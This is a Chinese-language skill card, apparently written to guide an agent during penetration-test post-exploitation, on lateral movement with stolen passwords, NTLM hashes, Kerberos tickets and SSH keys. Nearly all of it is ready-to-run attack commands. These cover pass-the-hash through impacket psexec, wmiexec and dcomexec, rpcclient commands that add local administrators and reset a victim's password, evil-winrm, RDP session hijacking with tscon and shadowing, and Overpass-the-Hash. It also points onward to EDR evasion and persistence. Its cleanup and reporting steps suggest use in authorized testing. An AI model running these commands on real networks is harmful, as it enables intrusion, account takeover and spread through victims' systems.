---
name: lateral-movement
description: >-
  手上有凭据（明文/hash/票据/私钥）要打下一台时用。触发：出现 `(Pwn3d!)`、SAM/NTDS 里脱出 hash、
  445 / 135 / 5985 / 3389 / 22 / 139 / 3306 开着、`STATUS_LOGON_FAILURE` 与 `STATUS_ACCESS_DENIED` 需要分清。
  优先 PtH / Overpass-the-Hash / Pass-the-Ticket 走认证面，爆破只作最后手段。
group: postexp
chain_stage: ⑪ 拿权后·横向
absorbed:
  - credential-lateral §3 横向执行（3.1–3.9）
  - 端口→协议矩阵
  - smb-lateral-movement / windows-lateral-movement / linux-lateral-movement
  - offensive-lateral-movement / database-lateral-pivot
version: 1.0.0
---

# 横向移动（凭据 → 下一台）

## 一、触发信号

- 手上已有凭据：明文口令、NTLM hash、ccache/kirbi 票据、SSH 私钥、数据库连接串。
- 端口面命中：`445` SMB、`135` RPC/WMI/DCOM、`5985/5986` WinRM、`3389` RDP、`22` SSH、`139` NetBIOS-SSN、`3306` MySQL。
- 返回码/文案：`STATUS_LOGON_FAILURE`（凭据错）、`STATUS_ACCESS_DENIED`（凭据对、权限不够）、`rpc_s_access_denied`、`NT_STATUS_ACCOUNT_LOCKED_OUT`、`KRB_AP_ERR_SKEW`（时钟偏差 >5min）、`KRB_AP_ERR_MODIFIED`（SPN 不匹配）、`WinRM::WSMV::CreatePipeline`（认证方式不匹配）。
- `nxc` 行尾 `(Pwn3d!)` = 该账号在目标上是本地管理员，这是入场券不是终点。

## 二、判据

| 级别 | 判定 | 门槛 |
|---|---|---|
| `lateral-confirmed` | 在目标上拿到**命令执行回显**（`whoami`/`hostname`）且身份与预期一致（`nt authority\system`、`DOM\user`） | 必须有回显；只有 `[+]` 不算拿下 |
| `lateral-unverified` | 认证成功（`[+]` 或 `Pwn3d!`），但命令无回显 | 进台账，不进报告 |
| `lateral-hint` | 端口开、协议探测有 banner、还没拿到可用凭据 | 记端口 + banner + 探测命令 |
| `false-positive` | 用自己新建的账号打进去（`self_created`）；或只看到端口开就写"已控制" | 只留过程，不计分 |

硬门槛：hash 类凭据**先判能不能直接过**再谈破解——NTLM 直接 PtH、Kerberos 票据直接 PttT，脱不出来不等于不能用。

## 三、命令（逐端口，先认证面后爆破）

### 3.1 通用三连（凭据有效性 + 签名 + 是否管理员）

```bash
nxc smb <TARGET> -u '<USER>' -p '<PASS>' -d '<DOM>'
nxc smb <TARGET> -u '<USER>' -H '<NTHASH>' -d '<DOM>' --continue-on-success
ntpdate -u <DC> 2>/dev/null; date -u        # 偏差 >5min 之后全 KRB_AP_ERR_SKEW
```

### 3.2 445 — SMB（主力，PtH 首选）

```bash
impacket-psexec  -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>' 'cmd.exe /c whoami && hostname'   # 服务创建，最稳最响
impacket-wmiexec -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>' 'whoami /priv'                    # 无服务落地
impacket-smbexec -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>'                                   # 半交互
impacket-atexec  -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>' 'whoami'                          # 计划任务
smbclient.py -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>' -share C$ -c 'ls; put /tmp/t.exe t.exe'
```

判据：`nt authority\system` 或 `DOM\user` 回显；`Found writable share ADMIN$` + `Starting service` 是成功链路的必经行。
清理：`sc.exe stop PSEXESVC && sc.exe delete PSEXESVC && del C:\Windows\PSEXESVC.exe`。

### 3.3 135 — RPC / WMI / DCOM（无服务落地）

```bash
impacket-wmiexec  -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>' 'ipconfig /all'
impacket-dcomexec -object MMC20 -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>' 'cmd /c whoami'
rpcclient -U '<DOM>/<USER>%<PASS>' <TARGET> -c 'net localgroup administrators <USER> /add'
rpcclient -U '<DOM>/<USER>%<PASS>' <TARGET> -c 'setuserinfo2 <VICTIM> 23 <NEWPASS>'
```

判据：`Launching command shell` 后出回显；`rpcclient` 回 `result was NT_STATUS_OK`。
无回显但无报错 = 输出文件被 AV 拦（WMI 走 `ADMIN$\__<ts>` 回传），换 `-share` 重试。

### 3.4 5985 / 5986 — WinRM（自带文件上下行）

```bash
nxc winrm <TARGET> -u '<USER>' -p '<PASS>' -d '<DOM>' -x 'whoami /priv'
nxc winrm <TARGET> -u '<USER>' -H '<NTHASH>' -d '<DOM>' -x 'whoami /priv'
evil-winrm -i <TARGET> -u '<USER>' -H '<NTHASH>'                       # 会话内 upload / download 可搬文件
evil-winrm -i <TARGET> -u '<USER>' -p '<PASS>' -S -P 5986              # 5986 + TLS
```

判据：`Info: Establishing connection to remote endpoint` + PS 提示符；`nxc` 打 `(Pwn3d!)`。

### 3.5 3389 — RDP（PtH 走 Restricted Admin）

```bash
nxc smb <TARGET> -u '<USER>' -p '<PASS>' -M rdp -o ACTION=enable                # 若未开
xfreerdp /v:<TARGET> /u:<USER> /d:<DOM> /pth:<NTHASH> /restricted-admin /cert-ignore +auth-only
query user; qwinsta; tscon 3 /dest:rdp-tcp#2                                   # 会话接管（需 SYSTEM）
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f
mstsc /shadow:3 /v:<TARGET> /control                                          # 影子桌面，不动他密码
```

判据：`+auth-only` 退出码 0 = 凭据可过；`tscon` 无输出即成功（之后重连直接落进目标会话）。

### 3.6 22 — SSH（Linux 主战场）

```bash
sshpass -p '<PASS>' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null '<USER>'@<TARGET> 'id; hostname'
chmod 600 /tmp/id_rsa && ssh -i /tmp/id_rsa -o StrictHostKeyChecking=no '<USER>'@<TARGET> 'id'
ssh -o PreferredAuthentications=publickey -o BatchMode=yes -i /tmp/id_rsa '<USER>'@<TARGET> true && echo AUTH_OK
```

判据：`AUTH_OK` + `uid=` 回显。`Permission denied (publickey)` 是凭据问题，`Connection refused` 是服务/端口问题，两者分开记。

### 3.7 139 — NetBIOS-SSN（只开 139 的老段）

```bash
nxc smb <TARGET> -u '<USER>' -p '<PASS>' --port 139
smbclient -L //<TARGET>/ -p 139 -U '<DOM>/<USER>%<PASS>'
rpcclient -p 139 -U '<DOM>/<USER>%<PASS>' <TARGET> -c 'enumdomusers'
enum4linux-ng -A <TARGET> -u '<USER>' -p '<PASS>'
```

判据：`smbclient -L` 列共享 / `enumdomusers` 出用户列表。139 只跑过 SMB1 协商，很多现代命令失败是协议限制，不是权限不足。

### 3.8 3306 — MySQL（凭据直取，不爆破）

```bash
mysql -h <TARGET> -u '<USER>' -p'<PASS>' -e 'select user(),current_user(),version();'
mysql -h <TARGET> -u '<USER>' -p'<PASS>' -N -e "select table_schema,table_name,table_rows from information_schema.tables order by table_rows desc limit 20;"
mysql -h <TARGET> -u '<USER>' -p'<PASS>' -e "select @@secure_file_priv, @@version_compile_os;"
```

判据：`current_user()` 返回目标账号 + `information_schema` 有行 = 库权限成立；`secure_file_priv` 为空才谈 `INTO OUTFILE`。

### 3.9 认证面优先链（PtH → Overpass → PttT，爆破排最后）

```bash
# ① PtH：NTLM 直接过
impacket-psexec -hashes ':<NTHASH>' '<DOM>/<USER>@<TARGET>'
# ② Overpass-the-Hash：NTLM → TGT，之后全走 Kerberos（不再产生 NTLM 认证日志）
impacket-getTGT -hashes ':<NTHASH>' '<DOM>/<USER>' -dc-ip <DC>
export KRB5CCNAME=/tmp/<USER>.ccache
impacket-psexec -k -no-pass '<DOM>/<USER>@<TARGET>.<DOM>'
# ③ PttT：拿到的票据直接注入使用
export KRB5CCNAME=/tmp/<USER>.ccache; klist
impacket-wmiexec -k -no-pass '<DOM>/<USER>@<TARGET>.<DOM>' 'hostname'
# ④ 爆破：仅在前三条全不通，且已读锁定策略后
nxc smb <TARGET> --pass-pol -u '<USER>' -p '<PASS>'
```

判据：②③ 成功时 4624 的 `AuthenticationPackageName` 为 `Kerberos`（NTLM 面消失）；`klist` 能看到 `krbtgt/<DOM>@<DOM>`。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 本地管理员（单机） | 脱本地凭据，找可复用的域账号 | `host-credential-harvest` |
| 域用户凭据 + 88/389 可达 | Kerberoast / AS-REP / ACL / ADCS | `ad-domain-dominance` |
| 多台同口令 / 同 hash | 批量验证，标出管理员登录面 | 本卡 §3.2 批量 `--continue-on-success` |
| 数据库凭据 | 从 DB 到 OS（UDF / xp_cmdshell / COPY PROGRAM） | `db-privesc` |
| 云 AK/SK | 枚举权限、横向到云控制面 | `cloud-iam-privesc` |
| 落地被查杀 / EDR 拦 | 换载荷与执行方式 | `av-edr-evasion` |
| 要长期驻留 | 持久化选型（用户层/服务/内核） | `windows-persistence`、`linux-persistence` |

## 五、常见假阴性（这几条会误判成打不进去）

1. **`STATUS_ACCESS_DENIED` 当成凭据错**：凭据是对的、权限不够；换有管理员权限的账号或先提权，别回去猜口令。
2. **PtH 失败就判"不支持"**：目标开 SMB 签名或强制 Kerberos 时 PtH 必失败，改走 Overpass-the-Hash（`getTGT` → `-k -no-pass`）。
3. **`KRB_AP_ERR_SKEW` 当成密码错**：时钟偏差 >5min；先对齐 DC 再重试，别连打十次把账号锁了。
4. **`evil-winrm` 认证失败就判 WinRM 没开**：`WinRM::WSMV::CreatePipeline` 多是认证方式问题（域账号要 `DOM\user` 或改 hash），先用 `nxc winrm` 判连通性。
5. **3389 上 PtH 失败就判 RDP 不可用**：很多环境 `DisableRestrictedAdmin=1`，改走会话劫持或 `tscon`。
6. **139 上跑 psexec 失败判"没权限"**：139 只跑 SMB1 协商，换 445 或 `rpcclient`。
7. **3306 用错源 IP 判"拒绝连接"**：MySQL 账号绑定 `user@host`，同一账号从不同源 IP 结果不同。

## 六、清理与留痕

- 落地必删：`PSEXESVC.exe` 与服务名、`ADMIN$\__*`、`C:\Windows\Temp\*.tmp`、`execute.bat`、`__output`。
- 开过的 RDP 策略复原：`fDenyTSConnections=1`、删 `Shadow` 键；`logoff <ID>` 前先确认不是真实用户在用。
- 加过的账号 / 改过的密码 / 改过的组必须回滚，并在清场表逐条记（谁、哪台、何时、恢复命令）。
- 每条横向留四列：**源主机 → 目标主机 + 凭据（打码）+ 命令原文 + 回显摘要**；报告靠这四列复现。
- 时间线对齐：横向动作 UTC 必须能对上目标 4624/4625，否则交付时会被质疑"不是从这台打的"。

## 七、与相邻卡的分工

`lateral-movement` 只管"用已有凭据打下一台并留痕"；凭据从哪来归 `host-credential-harvest`，落到域里怎么到域管归 `ad-domain-dominance`。
